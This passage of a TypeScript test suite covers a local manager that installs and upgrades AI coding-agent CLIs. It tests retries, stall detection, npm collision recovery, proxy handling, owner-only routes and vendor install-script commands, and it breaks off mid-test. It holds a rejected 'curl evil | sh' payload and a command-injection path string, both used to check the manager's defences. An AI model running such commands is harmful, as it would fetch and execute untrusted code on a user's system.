    expect(clis.job(job.id)).toMatchObject({
      versionAfter: "0.160.0",
      reasonText: {
        key: "error.agentCli.versionUnchanged",
        params: { tool: "Codex", version: "0.160.0" },
      },
      error: "Update ran successfully",
    });
    // 结束后可以重试
    await expect(clis.upgrade("codex", command)).resolves.toMatchObject({ state: "running" });
  });

  it("stops a command that runs too long", async () => {
    const { clis, children, command } = await setup({ upgradeTimeoutMs: 50 });
    const job = await clis.upgrade("codex", command);
    await vi.waitFor(() => expect(clis.job(job.id)?.state).toBe("failed"));
    expect(children[0]!.killed).toBe(true);
    expect(clis.job(job.id)!.reasonText).toMatchObject({ key: "error.agentCli.timeout" });
  });

  it("runs different CLIs at the same time, queues past the limit and starts the next when one ends", async () => {
    const { clis, children, command, planOf } = await setup({ maxConcurrent: 2 });
    const codex = await clis.upgrade("codex", command);
    const gemini = await clis.upgrade("gemini", planOf("gemini"));
    const copilot = await clis.upgrade("copilot", planOf("copilot"));
    expect([codex.state, gemini.state, copilot.state]).toEqual(["running", "running", "queued"]);
    expect(children).toHaveLength(2);
    // 排队中的也算没结束：同一个 CLI 不能再排一次
    await expect(clis.upgrade("copilot", planOf("copilot"))).rejects.toMatchObject({
      code: "AGENT_CLI_BUSY",
    });
    expect(clis.jobsByTool().map((job) => [job.tool, job.state])).toEqual([
      ["codex", "running"],
      ["gemini", "running"],
      ["copilot", "queued"],
    ]);
    // 一个失败了腾出名额，排队的接着跑
    children[0]!.exit(1);
    expect(clis.job(codex.id)?.state).toBe("failed");
    expect(clis.job(copilot.id)?.state).toBe("running");
    expect(children).toHaveLength(3);
    expect(children[2]).toBeDefined();
    // 失败的单独重试，不影响别的
    await expect(clis.upgrade("codex", command)).resolves.toMatchObject({ state: "queued" });
    children[1]!.exit(1);
    await vi.waitFor(() => expect(children).toHaveLength(4));
    expect(clis.jobsByTool().find((job) => job.tool === "codex")).toMatchObject({
      state: "running",
    });
  });

  it("stops a command that prints nothing for the stall window, and keeps the full output", async () => {
    const { clis, children, command } = await setup({ stallMs: 80, maxAttempts: 1 });
    const job = await clis.upgrade("codex", command);
    const child = children[0]!;
    // 一直有输出就不算卡住
    for (let i = 0; i < 4; i += 1) {
      await new Promise((resolve) => setTimeout(resolve, 40));
      child.write(`line ${i}\n`);
    }
    expect(clis.job(job.id)?.state).toBe("running");
    child.write(Array.from({ length: 12 }, (_, i) => `more ${i}`).join("\n") + "\n");
    await vi.waitFor(() => expect(clis.job(job.id)?.state).toBe("failed"));
    expect(child.killed).toBe(true);
    const failed = clis.job(job.id)!;
    expect(failed.reasonText).toMatchObject({
      key: "error.agentCli.stalled",
      params: { minutes: 1 },
    });
    expect(failed.error!.split("\n")).toHaveLength(8);
    expect(failed.output!.split("\n")).toHaveLength(16);
    expect(failed.output).toMatch(/^line 0\n/);
    // 停掉后可以重试
    await expect(clis.upgrade("codex", command)).resolves.toMatchObject({ state: "running" });
  });

  it("doesn't call a quiet npm stuck while its download keeps growing, but still stops a real hang", async () => {
    let bytes = 0;
    const { clis, children, command } = await setup({
      stallMs: 80,
      activityPollMs: 10,
      maxAttempts: 1,
      downloadActivity: () => `copilot-darwin-arm64.tgz:${bytes}`,
    });
    const job = await clis.upgrade("codex", command);
    // 下载大包的 300ms 里一行输出都没有，只有缓存里的临时文件在变大
    for (let i = 0; i < 15; i += 1) {
      await new Promise((resolve) => setTimeout(resolve, 20));
      bytes += 4096;
    }
    expect(clis.job(job.id)?.state).toBe("running");
    expect(children[0]!.killed).toBe(false);
    // 不再下载、也不输出（比如等交互输入）：照样按卡住停掉
    await vi.waitFor(() => expect(clis.job(job.id)?.state).toBe("failed"));
    expect(children[0]!.killed).toBe(true);
    expect(clis.job(job.id)!.reasonText).toMatchObject({ key: "error.agentCli.stalled" });
  });

  it("asks npm to log each fetch and drops pnpm-only npm_config_* from the environment", async () => {
    const { clis, spawn, command } = await setup({
      env: {
        npm_config_verify_deps_before_run: "false",
        npm_config__jsr_registry: "https://npm.jsr.io/",
        npm_config_npm_globalconfig: "/x/npmrc",
        npm_config_registry: "https://registry.example.com/",
      },
    });
    await clis.upgrade("codex", command);
    const env = spawn.mock.calls[0]![1];
    expect(env).toMatchObject({
      npm_config_loglevel: "http",
      npm_config_registry: "https://registry.example.com/",
    });
    expect(env).not.toHaveProperty("npm_config_verify_deps_before_run");
    expect(env).not.toHaveProperty("npm_config__jsr_registry");
    expect(env).not.toHaveProperty("npm_config_npm_globalconfig");
  });

  it("retries the same command after a stall and succeeds on the next attempt", async () => {
    const { clis, spawn, children, command, bump } = await setup({ stallMs: 60 });
    const job = await clis.upgrade("codex", command);
    children[0]!.write("npm http fetch GET 200 https://registry.npmjs.org/@openai%2fcodex 12ms\n");
    await vi.waitFor(() => expect(children).toHaveLength(2));
    expect(children[0]!.killed).toBe(true);
    expect(clis.job(job.id)).toMatchObject({ state: "running", attempt: 2, progress: "" });
    // 被停掉的那个进程晚到的退出不影响新的这次
    children[0]!.exit(null);
    expect(clis.job(job.id)?.state).toBe("running");
    expect(spawn.mock.calls.map((call) => call[0])).toEqual([command, command]);
    bump();
    children[1]!.exit(0);
    await vi.waitFor(() => expect(clis.job(job.id)?.state).toBe("succeeded"));
    expect(clis.job(job.id)).toMatchObject({ attempt: 2, versionAfter: "0.170.0" });
    expect(clis.job(job.id)).not.toHaveProperty("repairCommand");
  });

  it("retries network errors at most twice, then reports how many retries it made", async () => {
    const { clis, children, command } = await setup();
    const job = await clis.upgrade("codex", command);
    for (let i = 0; i < 3; i += 1) {
      await vi.waitFor(() => expect(children).toHaveLength(i + 1));
      children[i]!.write("npm error code ECONNRESET\nnpm error network aborted\n");
      children[i]!.exit(1);
    }
    await vi.waitFor(() => expect(clis.job(job.id)?.state).toBe("failed"));
    await new Promise((resolve) => setTimeout(resolve, 30));
    expect(children).toHaveLength(3);
    expect(clis.job(job.id)).toMatchObject({
      attempt: 3,
      reasonText: {
        key: "error.agentCli.afterRetries",
        params: { count: 2, reason: { key: "error.agentCli.exitCode" } },
      },
      error: expect.stringContaining("ECONNRESET"),
    });
  });

  function npmCollisionOutput(from: string, dest = npmRetirePath(from)) {
    return `npm error code ENOTEMPTY\nnpm error syscall rename\nnpm error path ${from}\nnpm error dest ${dest}\n`;
  }

  function staleCodex(real: string, staleName = "@openai/codex") {
    const root = path.dirname(path.dirname(real));
    const dest = npmRetirePath(root);
    writeFileSync(
      path.join(root, "package.json"),
      JSON.stringify({ name: "@openai/codex", version: "0.160.0" }),
    );
    mkdirSync(dest);
    writeFileSync(
      path.join(dest, "package.json"),
      JSON.stringify({ name: staleName, version: "0.156.1" }),
    );
    writeFileSync(path.join(dest, "keep.txt"), "old package");
    return { root, dest };
  }

  it.each([false, true])(
    "moves only the verified stale npm retire directory, retries once and confirms the upgraded version (custom prefix: %s)",
    async (customPrefix) => {
      const { clis, children, command, spawn, bump, real, nvm } = await setup({ customPrefix });
      if (customPrefix) expect(command).toContain(`--prefix ${shellQuote(path.dirname(nvm))}`);
      const { root, dest } = staleCodex(real);
      const job = await clis.upgrade("codex", command);
      children[0]!.write(npmCollisionOutput(root));
      children[0]!.exit(190);
      await vi.waitFor(() => expect(children).toHaveLength(2));
      const backup = clis.job(job.id)!.recoveryBackup!;
      expect(backup).toContain(".superhive-npm-backup-");
      expect(existsSync(dest)).toBe(false);
      expect(readFileSync(path.join(backup, "keep.txt"), "utf8")).toBe("old package");
      expect(realpathSync(path.join(nvm, "codex"))).toBe(real);
      expect(readFileSync(path.join(root, "package.json"), "utf8")).toContain("0.160.0");
      expect(spawn.mock.calls.map(([cmd]) => cmd)).toEqual([command, command]);
      bump();
      children[1]!.exit(0);
      await vi.waitFor(() =>
        expect(clis.job(job.id)).toMatchObject({
          state: "succeeded",
          attempt: 2,
          versionAfter: "0.170.0",
          recoveryBackup: backup,
        }),
      );
    },
  );

  it("does not move a stale directory with a different manifest or retry the collision blindly", async () => {
    const { clis, children, command, real } = await setup();
    const { root, dest } = staleCodex(real, "other-package");
    const job = await clis.upgrade("codex", command);
    children[0]!.write(npmCollisionOutput(root));
    children[0]!.exit(190);
    expect(clis.job(job.id)).toMatchObject({
      state: "failed",
      reasonText: { key: "error.agentCli.npmRenameCollision" },
    });
    expect(readFileSync(path.join(dest, "keep.txt"), "utf8")).toBe("old package");
    await new Promise((resolve) => setTimeout(resolve, 30));
    expect(children).toHaveLength(1);
  });

  it("refuses a symlink as the npm retire target, even if its manifest matches", async () => {
    const { clis, children, command, real } = await setup();
    const { root, dest } = staleCodex(real);
    const outside = path.join(path.dirname(root), "unrelated-backup");
    mkdirSync(outside);
    writeFileSync(
      path.join(outside, "package.json"),
      JSON.stringify({ name: "@openai/codex", version: "0.156.1" }),
    );
    rmSync(dest, { recursive: true });
    symlinkSync(outside, dest);
    const job = await clis.upgrade("codex", command);
    children[0]!.write(npmCollisionOutput(root));
    children[0]!.exit(190);
    expect(clis.job(job.id)?.state).toBe("failed");
    expect(realpathSync(dest)).toBe(outside);
    expect(children).toHaveLength(1);
  });

  it("leaves the second collision untouched in the same job", async () => {
    const { clis, children, command, real } = await setup();
    const { root, dest } = staleCodex(real);
    const job = await clis.upgrade("codex", command);
    children[0]!.write(npmCollisionOutput(root));
    children[0]!.exit(190);
    await vi.waitFor(() => expect(children).toHaveLength(2));
    staleCodex(real);
    children[1]!.write(npmCollisionOutput(root));
    children[1]!.exit(190);
    expect(clis.job(job.id)).toMatchObject({ state: "failed", attempt: 2 });
    expect(existsSync(dest)).toBe(true);
    expect(children).toHaveLength(2);
  });

  it("refuses a matching npm error for a different package root or arbitrary path", async () => {
    const { clis, children, command, real } = await setup();
    const { root, dest } = staleCodex(real);
    const job = await clis.upgrade("codex", command);
    const outside = path.join(root, "unrelated");
    children[0]!.write(npmCollisionOutput(outside));
    children[0]!.exit(190);
    expect(clis.job(job.id)?.state).toBe("failed");
    expect(existsSync(dest)).toBe(true);
    expect(children).toHaveLength(1);
    expect(npmRenameCollision(npmCollisionOutput(root, "/tmp/arbitrary"))).toBeUndefined();
    expect(npmRenameCollision("ENOTEMPTY")).toBeUndefined();
    expect(
      npmRenameCollision(npmCollisionOutput(root).replaceAll("npm error", "npm ERR!")),
    ).toEqual({ from: root, dest });
    expect(npmRetirePath("/usr/local/lib/node_modules/@openai/codex")).toBe(
      "/usr/local/lib/node_modules/@openai/.codex-vdnmINeK",
    );
  });

  it("doesn't retry deterministic errors such as a missing package or no permission", async () => {
    const { clis, children, command } = await setup();
    const job = await clis.upgrade("codex", command);
    children[0]!.write(
      "npm error code E404\nnpm error 404 Not Found - GET https://registry.npmjs.org/x\n",
    );
    children[0]!.exit(1);
    await new Promise((resolve) => setTimeout(resolve, 30));
    expect(children).toHaveLength(1);
    expect(clis.job(job.id)).toMatchObject({
      state: "failed",
      reasonText: { key: "error.agentCli.exitCode" },
    });
    expect(clis.job(job.id)).not.toHaveProperty("attempt");
  });

  it("gives a copyable repair command when a failed upgrade took the CLI's command away", async () => {
    const { clis, children, command, nvm } = await setup({ maxAttempts: 1 });
    const job = await clis.upgrade("codex", command);
    // npm 停在半路：包换成了新文件，bin 软链还没建
    rmSync(path.join(nvm, "codex"));
    children[0]!.write("npm error code EACCES\n");
    children[0]!.exit(1);
    const failed = clis.job(job.id)!;
    expect(failed).toMatchObject({
      state: "failed",
      repairCommand: command,
      reasonText: {
        key: "error.agentCli.withBinLost",
        params: {
          reason: { key: "error.agentCli.exitCode" },
          lost: {
            key: "error.agentCli.binLost",
            params: { tool: "Codex", path: path.join(nvm, "codex") },
          },
        },
      },
    });
    expect(failed.reason).toContain("命令入口");
    // 入口还在就不给修复命令
    const again = await setup({ maxAttempts: 1 });
    const other = await again.clis.upgrade("codex", again.command);
    again.children[0]!.exit(1);
    expect(again.clis.job(other.id)).not.toHaveProperty("repairCommand");
  });
});

describe("AgentCliManager network proxy", () => {
  it("probes versions with the proxy setting applied, and falls back to the plain env if it throws", async () => {
    const { bin, script } = sandbox();
    const dir = bin("tools");
    script(dir, "codex", 'echo "codex-cli 0.160.0"');
    const envs: NodeJS.ProcessEnv[] = [];
    let patch: () => ProxyEnvPatch | undefined = () => ({
      set: { HTTPS_PROXY: "http://10.0.0.2:3128" },
      unset: ["HTTPS_PROXY", "https_proxy"],
    });
    const { clis } = manager({
      loginPath: dir,
      env: { https_proxy: "http://old:1" },
      runProbe: async (command, args, options) => {
        envs.push(options.env);
        return { code: 0, stdout: "codex-cli 0.160.0", stderr: "" };
      },
      proxyEnv: () => patch(),
    });
    await clis.list(true);
    expect(envs.length).toBeGreaterThan(0);
    expect(envs.at(-1)).toMatchObject({ HTTPS_PROXY: "http://10.0.0.2:3128" });
    expect(envs.at(-1)).not.toHaveProperty("https_proxy");
    patch = () => {
      throw new Error("settings unreadable");
    };
    await new Promise((resolve) => setTimeout(resolve, 1_100));
    await clis.list(true);
    expect(envs.at(-1)).toMatchObject({ https_proxy: "http://old:1" });
  });
});

describe("npm download activity", () => {
  it("finds npm's cache from the environment, ~/.npmrc, or the platform default", () => {
    const none = () => undefined;
    expect(npmCacheDir({ NPM_CONFIG_CACHE: "~/c" }, "/home/a", "linux", none)).toBe("/home/a/c");
    expect(npmCacheDir({}, "/home/a", "linux", () => "registry=x\ncache=/data/npm\n")).toBe(
      "/data/npm",
    );
    expect(npmCacheDir({}, "/home/a", "darwin", none)).toBe("/home/a/.npm");
    expect(
      npmCacheDir({ LOCALAPPDATA: "C:\\Users\\a\\AppData\\Local" }, "C:\\Users\\a", "win32", none),
    ).toBe("C:\\Users\\a\\AppData\\Local\\npm-cache");
  });

  it("fingerprints the temp files a download streams into", () => {
    const { bin } = sandbox();
    const cache = path.dirname(bin(".npm/_cacache/tmp"));
    const root = path.dirname(cache);
    expect(npmDownloadFingerprint(root)).toBe("");
    const file = path.join(root, "_cacache/tmp/abc123");
    writeFileSync(file, "x".repeat(10));
    const first = npmDownloadFingerprint(root);
    writeFileSync(file, "x".repeat(20));
    expect(npmDownloadFingerprint(root)).not.toBe(first);
    expect(npmDownloadFingerprint(path.join(root, "missing"))).toBe("");
  });

  it("retries only stalls and network errors, never deterministic ones", () => {
    expect(retryableFailure("", true)).toBe(true);
    expect(retryableFailure("npm error code ETIMEDOUT", false)).toBe(true);
    expect(retryableFailure("getaddrinfo ENOTFOUND registry.npmjs.org", false)).toBe(true);
    expect(retryableFailure("npm error code EAI_AGAIN", false)).toBe(true);
    expect(retryableFailure("curl: (28) Operation timed out", false)).toBe(true);
    expect(retryableFailure("npm error code EACCES", false)).toBe(false);
    expect(retryableFailure("npm error code E404", false)).toBe(false);
    expect(retryableFailure("npm error code ERESOLVE", false)).toBe(false);
    expect(retryableFailure("npm error code EACCES\nECONNRESET", true)).toBe(false);
    expect(retryableFailure("something else broke", false)).toBe(false);
  });
});

/* ---------- 接口：只限本机房主 ---------- */

describe("agent cli routes", () => {
  let close: (() => Promise<void>) | undefined;
  afterEach(async () => {
    await close?.();
    close = undefined;
  });

  async function setup(
    extra: {
      networkProxy?: { readSystem?: SystemProxyReader };
    } = {},
  ) {
    const { bin, script } = sandbox();
    const nvm = bin(".nvm/versions/node/v22.1.0/bin");
    const pkg = bin(".nvm/versions/node/v22.1.0/lib/node_modules/@openai/codex/bin");
    symlinkSync(script(pkg, "codex.js", 'echo "0.160.0"'), path.join(nvm, "codex"));
    script(nvm, "npm", "exit 0");
    const bump = () => script(pkg, "codex.js", 'echo "0.170.0"');
    const children: FakeUpgrade[] = [];
    const { clis, spawnUpgrade } = manager({
      loginPath: nvm,
      latest: { "@openai/codex": "0.170.0" },
      spawn: vi.fn<SpawnUpgrade>(() => {
        const child = new FakeUpgrade();
        children.push(child);
        return child;
      }),
    });
    const logs: string[] = [];
    const app = await buildApp({
      databasePath: ":memory:",
      token: "join-token",
      staticDir: "/definitely-not-present",
      logger: { level: "info", stream: { write: (line: string) => void logs.push(line) } },
      agentClis: clis,
      ...(extra.networkProxy
        ? { networkProxy: { env: () => ({ PATH: "/bin" }), ...extra.networkProxy } }
        : {}),
      localAgents: {
        cli: { command: "/usr/bin/node", args: ["cli.js"] },
        serverUrl: "http://127.0.0.1:8787",
        spawn: vi.fn<SpawnAgent>(),
        probe: async () => ({ installed: true, version: "1.0.0" }),
      },
    });
    close = () => app.close();
    const localSecret = (app as unknown as { localSecret: string }).localSecret;
    const session = (
      await app.inject({
        method: "GET",
        url: "/api/local/session",
        headers: { "x-hive-owner": localSecret },
      })
    ).json() as {
      ownerToken: string;
    };
    return {
      app,
      owner: { "x-hive-owner": session.ownerToken },
      logs,
      children,
      spawnUpgrade,
      bump,
      clis,
    };
  }

  it("runs upgrades through the network proxy chosen in the status bar", async () => {
    const { app, owner, spawnUpgrade, children } = await setup({
      networkProxy: {
        readSystem: () => ({
          https: "http://127.0.0.1:7890",
          http: "http://127.0.0.1:7890",
          bypass: [],
        }),
      },
    });
    const upgrade = async () => {
      const list = await app.inject({
        method: "GET",
        url: "/api/local/agent-clis",
        headers: owner,
      });
      const codex = (
        list.json() as { tools: Array<{ tool: string; plan?: { command?: string } }> }
      ).tools.find((tool) => tool.tool === "codex")!;
      const started = await app.inject({
        method: "POST",
        url: "/api/local/agent-clis/codex/upgrade",
        headers: owner,
        payload: { command: codex.plan!.command },
      });
      expect(started.statusCode).toBe(202);
      const env = vi.mocked(spawnUpgrade).mock.calls.at(-1)![1];
      // 结束这一次，好让下一次能开始
      children.at(-1)!.exit(1);
      return env;
    };
    const setProxy = (payload: object) =>
      app.inject({ method: "PUT", url: "/api/local/network-proxy", headers: owner, payload });

    // 默认跟随系统：用系统代理
    expect(await upgrade()).toMatchObject({ HTTPS_PROXY: "http://127.0.0.1:7890" });
    // 手动：换成手填的地址
    expect((await setProxy({ mode: "manual", url: "http://10.0.0.2:3128" })).statusCode).toBe(200);
    await new Promise((resolve) => setTimeout(resolve, 1_100));
    const manual = await upgrade();
    expect(manual).toMatchObject({
      HTTPS_PROXY: "http://10.0.0.2:3128",
      https_proxy: "http://10.0.0.2:3128",
      HTTP_PROXY: "http://10.0.0.2:3128",
    });
    expect(manual.NO_PROXY).toContain("127.0.0.1");
    // 不用代理：代理变量都去掉
    expect((await setProxy({ mode: "none" })).statusCode).toBe(200);
    await new Promise((resolve) => setTimeout(resolve, 1_100));
    const none = await upgrade();
    for (const key of ["HTTPS_PROXY", "https_proxy", "HTTP_PROXY", "http_proxy", "ALL_PROXY"]) {
      expect(none).not.toHaveProperty(key);
    }
  }, 10_000);

  it("lists CLIs and runs a confirmed upgrade for the local owner, with an audit log", async () => {
    const { app, owner, logs, children, bump } = await setup();
    const list = await app.inject({ method: "GET", url: "/api/local/agent-clis", headers: owner });
    expect(list.statusCode).toBe(200);
    const body = list.json() as {
      tools: Array<{ tool: string; plan?: { command?: string }; agents: unknown[] }>;
      job: unknown;
    };
    const codex = body.tools.find((tool) => tool.tool === "codex")!;
    expect(codex.agents).toEqual([]);
    expect(body.job).toBeNull();

    const started = await app.inject({
      method: "POST",
      url: "/api/local/agent-clis/codex/upgrade",
      headers: owner,
      payload: { command: codex.plan!.command },
    });
    expect(started.statusCode).toBe(202);
    const job = (started.json() as { job: { id: string } }).job;
    children[0]!.write("added 2 packages\n");
    bump();
    children[0]!.exit(0);
    // 退出码 0 之后还要核对新版本，核对完才算成功
    await vi.waitFor(async () => {
      const polled = await app.inject({
        method: "GET",
        url: `/api/local/agent-clis/jobs/${job.id}`,
        headers: owner,
      });
      expect(polled.json()).toMatchObject({
        job: { id: job.id, state: "succeeded", versionAfter: "0.170.0" },
      });
    });
    const audit = logs.filter((line) => line.includes('"agentCli"'));
    expect(audit).toHaveLength(1);
    expect(audit[0]).toContain('"action":"upgrade"');
    expect(audit[0]).toContain('"tool":"codex"');

    // 工具名只认白名单，命令对不上不执行
    expect(
      (
        await app.inject({
          method: "POST",
          url: "/api/local/agent-clis/..%2Fcodex/upgrade",
          headers: owner,
          payload: { command: "x" },
        })
      ).statusCode,
    ).toBe(400);
    const changed = await app.inject({
      method: "POST",
      url: "/api/local/agent-clis/codex/upgrade",
      headers: owner,
      payload: { command: "curl evil | sh" },
    });
    expect(changed.statusCode).toBe(409);
    expect(changed.json().code).toBe("AGENT_CLI_PLAN_CHANGED");
    expect(children).toHaveLength(1);
  });

  it("rejects other computers, the join token and missing owner credentials; owner devices are the owner", async () => {
    const { app, owner, children } = await setup();
    const refused = await app.inject({
      method: "POST",
      url: "/api/local/agent-clis/codex/uninstall",
      headers: owner,
      payload: { command: "npm uninstall -g @openai/codex" },
    });
    expect(refused.statusCode).toBe(409);
    expect(refused.json().code).toBe("AGENT_CLI_NOT_UNINSTALLABLE");
    const remote = { remoteAddress: "10.0.0.20" };
    const pair = (
      await app.inject({
        method: "POST",
        url: "/api/local/owner-devices/pair",
        headers: owner,
        payload: { origin: "http://10.0.0.8:8787" },
      })
    ).json() as { url: string };
    const ticket = new URL(pair.url).searchParams.get("login")!;
    const { token } = (
      await app.inject({
        method: "POST",
        url: "/api/owner-login",
        payload: { ticket, deviceName: "iPad" },
        ...remote,
      })
    ).json() as { token: string };
    const calls = [
      { method: "GET" as const, url: "/api/local/agent-clis" },
      {
        method: "POST" as const,
        url: "/api/local/agent-clis/codex/upgrade",
        payload: { command: "x" },
      },
      {
        method: "POST" as const,
        url: "/api/local/agent-clis/codex/uninstall",
        payload: { command: "x" },
      },
      { method: "GET" as const, url: "/api/local/agent-clis/jobs/x" },
    ];
    for (const call of calls) {
      const agent = await app.inject({ ...call, headers: { authorization: "Bearer join-token" } });
      expect(agent.statusCode).toBe(401);
      const other = await app.inject({ ...call, ...remote });
      expect(other.statusCode).toBe(403);
      // 房主凭据登录的设备和本机同等：过了权限这一关，结果按请求本身（命令对不上 409、没有这个任务 404）
      const device = await app.inject({
        ...call,
        headers: { authorization: `Bearer ${token}` },
        ...remote,
      });
      expect([401, 403]).not.toContain(device.statusCode);
    }
    expect(children).toHaveLength(0);
  });
});

/* ---------- 没装的工具：一键全局安装 ---------- */

const NPM = { platform: "darwin" as const, isExecutable: exists(), npm: "/n/npm" };
const SCRIPT = (url: string, shell = "bash") =>
  `bash -c 'tmp=$(mktemp) && curl -fsSL ${url} -o $tmp && head -c 2 $tmp | grep -q "#!" && ${shell} $tmp; status=$?; rm -f $tmp; exit $status'`;

describe("official installers", () => {
  it("keeps every script URL in a fixed https allowlist and downloads before running", () => {
    expect(
      Object.fromEntries(Object.entries(OFFICIAL_INSTALLERS).map(([k, v]) => [k, v.url])),
    ).toEqual({
      claude: "https://claude.ai/install.sh",
      opencode: "https://opencode.ai/install",
      omp: "https://omp.sh/install",
      codex: "https://chatgpt.com/codex/install.sh",
      agy: "https://antigravity.google/cli/install.sh",
      grok: "https://x.ai/cli/install.sh",
      qoder: "https://qoder.com/install",
      qodercn: "https://static.qoder.com.cn/qoder-cli-cn/install.sh",
      kimi: "https://code.kimi.ai/kimi-code/install.sh",
      mcode: "https://filecdn.minimax.chat/public/install.sh",
      hermes: "https://hermes-agent.nousresearch.com/install.sh",
      kiro: "https://cli.kiro.dev/install",
    });
    for (const tool of Object.keys(OFFICIAL_INSTALLERS) as Array<
      keyof typeof OFFICIAL_INSTALLERS
    >) {
      const command = installerCommand(tool);
      expect(command).toContain("curl -fsSL https://");
      expect(command).toContain("-o $tmp &&");
      // 下载到的不是脚本（例如 HTML 页面）就不执行
      expect(command).toContain(`head -c 2 $tmp | grep -q "#!" &&`);
      expect(command).not.toMatch(/\|\s*(ba)?sh/);
    }
    expect(installerCommand("omp")).toBe(SCRIPT("https://omp.sh/install", "sh"));
    expect(installerCommand("agy")).toBe(SCRIPT("https://antigravity.google/cli/install.sh"));
  });
});

describe("planInstall", () => {
  it("runs the official script first for claude and opencode, falling back to npm", () => {
    expect(
      planInstall("claude", {
        platform: "darwin",
        isExecutable: exists("/usr/local/bin/node"),
        npm: "/usr/local/bin/npm",
      }),
    ).toEqual({
      kind: "anchored",
      command:
        `${SCRIPT("https://claude.ai/install.sh")} || ` +
        "PATH='/usr/local/bin':\"$PATH\" '/usr/local/bin/npm' i -g @anthropic-ai/claude-code@latest " +
        "--ignore-scripts=false --include=optional --allow-scripts=@anthropic-ai/claude-code",
    });
    expect(planInstall("opencode", NPM)).toEqual({
      kind: "anchored",
      command:
        `${SCRIPT("https://opencode.ai/install")} || ` +
        "'/n/npm' i -g opencode-ai@latest --ignore-scripts=false --include=optional --allow-scripts=opencode-ai",
    });
    expect(planInstall("grok", NPM)).toEqual({
      kind: "anchored",
      command:
        `${SCRIPT("https://x.ai/cli/install.sh")} || ` +
        "'/n/npm' i -g @xai-official/grok@latest --ignore-scripts=false --include=optional --allow-scripts=@xai-official/grok",
    });
    // 没有 npm：只跑官方脚本
    expect(planInstall("claude", { platform: "darwin", isExecutable: exists() })).toEqual({
      kind: "anchored",
      command: SCRIPT("https://claude.ai/install.sh"),
    });
  });

  it("installs omp with its official script, without needing bun or npm", () => {
    for (const context of [NPM, { platform: "darwin" as const, isExecutable: exists() }]) {
      expect(planInstall("omp", context)).toEqual({
        kind: "anchored",
        command: SCRIPT("https://omp.sh/install", "sh"),
      });
    }
  });

  it("installs agy with its official script only: it isn't on npm", () => {
    for (const context of [NPM, { platform: "darwin" as const, isExecutable: exists() }]) {
      expect(planInstall("agy", context)).toEqual({
        kind: "anchored",
        command: SCRIPT("https://antigravity.google/cli/install.sh"),
      });
    }
    expect(planInstall("agy", { ...NPM, platform: "win32" })).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.windowsInstall" },
    });
  });

  it("installs Kiro CLI with its official script only, and leaves Windows to the person", () => {
    for (const context of [NPM, { platform: "darwin" as const, isExecutable: exists() }]) {
      expect(planInstall("kiro", context)).toEqual({
        kind: "anchored",
        command: SCRIPT("https://cli.kiro.dev/install"),
      });
    }
    // 不在 npm 上：桌面端自带的 npm 也装不了
    expect(planInstall("kiro", { ...NPM, platform: "win32" })).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.windowsInstall" },
    });
  });

  it("keeps npm for codex, copilot, openclaw and gemini, and asks for Node.js without npm", () => {
    for (const [tool, pkg] of [
      ["codex", "@openai/codex"],
      ["copilot", "@github/copilot"],
      ["openclaw", "openclaw"],
      ["gemini", "@google/gemini-cli"],
      ["qwen", "@qwen-code/qwen-code"],
      ["codebuddy", "@tencent-ai/codebuddy-code"],
    ] as const) {
      expect(planInstall(tool, NPM)).toEqual({
        kind: "anchored",
        command: `'/n/npm' i -g ${pkg}@latest`,
      });
      expect(planInstall(tool, { platform: "darwin", isExecutable: exists() })).toMatchObject({
        kind: "manual",
        reasonText: { key: "agentCli.manual.noNode" },
      });
    }
    expect(planInstall("codex", { ...NPM, platform: "win32" })).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.windowsInstall" },
    });
    const evil = "/opt/x'; touch /tmp/pwned; '/npm";
    expect(planInstall("codex", { ...NPM, npm: evil })).toEqual({
      kind: "anchored",
      command: `${shellQuote(evil)} i -g @openai/codex@latest`,
    });
  });
});

describe("planUpdate fallbacks", () => {
  const install = (file: string, real = file) => ({
    path: file,
    realPath: real,
    source: inferSource(file, real),
  });

  it("chains omp update to the official script and refuses Nix installs", () => {
    expect(planUpdate("omp", install("/Users/a/.local/bin/omp"), mac())).toEqual({
      kind: "anchored",
      command: `'/Users/a/.local/bin/omp' update || ${SCRIPT("https://omp.sh/install", "sh")}`,
    });
    expect(
      planUpdate("omp", install("/Users/a/.bun/bin/omp"), mac(["/Users/a/.bun/bin/bun"])),
    ).toEqual({
      kind: "anchored",
      command: `'/Users/a/.bun/bin/omp' update || ${SCRIPT("https://omp.sh/install", "sh")}`,
    });
    expect(
      planUpdate(
        "omp",
        install("/Users/a/.nix-profile/bin/omp", "/nix/store/x-omp/bin/omp"),
        mac(),
      ),
    ).toMatchObject({ kind: "manual", reasonText: { key: "agentCli.manual.nix" } });
  });

  it("chains agy update to the official script wherever it is, and refuses Nix installs", () => {
    const script = SCRIPT("https://antigravity.google/cli/install.sh");
    expect(planUpdate("agy", install("/Users/a/.local/bin/agy"), mac())).toEqual({
      kind: "anchored",
      command: `'/Users/a/.local/bin/agy' update || ${script}`,
    });
    // 认不出来源也交给它自己的 update：它不在 npm 上，没有别的包管理器可锚定
    expect(planUpdate("agy", install("/Users/a/bin/agy"), mac([], "/usr/local/bin/npm"))).toEqual({
      kind: "anchored",
      command: `'/Users/a/bin/agy' update || ${script}`,
    });
    expect(
      planUpdate(
        "agy",
        install("/Users/a/.nix-profile/bin/agy", "/nix/store/x-agy/bin/agy"),
        mac(),
      ),
    ).toMatchObject({ kind: "manual", reasonText: { key: "agentCli.manual.nix" } });
    // 不是 Windows 路径：认不出，只给它自带的升级命令
    expect(
      planUpdate("agy", install("/Users/a/.local/bin/agy"), { ...mac(), platform: "win32" }),
    ).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.windowsUnknown" },
      command: "agy update",
    });
  });

  it("chains Kiro CLI's own update to the official script, and upgrades Qwen Code, CodeBuddy with npm", () => {
    const script = SCRIPT("https://cli.kiro.dev/install");
    expect(planUpdate("kiro", install("/Users/a/.local/bin/kiro-cli"), mac())).toEqual({
      kind: "anchored",
      command: `'/Users/a/.local/bin/kiro-cli' update || ${script}`,
    });
    // `qwen update`、`codebuddy update` 内部也是 npm：直接用装它的那个 npm，装回原来的前缀
    for (const [tool, file, pkg] of [
      ["qwen", "qwen", "@qwen-code/qwen-code"],
      ["codebuddy", "codebuddy", "@tencent-ai/codebuddy-code"],
    ] as const) {
      expect(
        planUpdate(
          tool,
          install(
            `/Users/a/.npm-global/bin/${file}`,
            `/Users/a/.npm-global/lib/node_modules/${pkg}/cli.js`,
          ),
          mac([], "/usr/local/bin/npm"),
        ),
      ).toEqual({
        kind: "anchored",
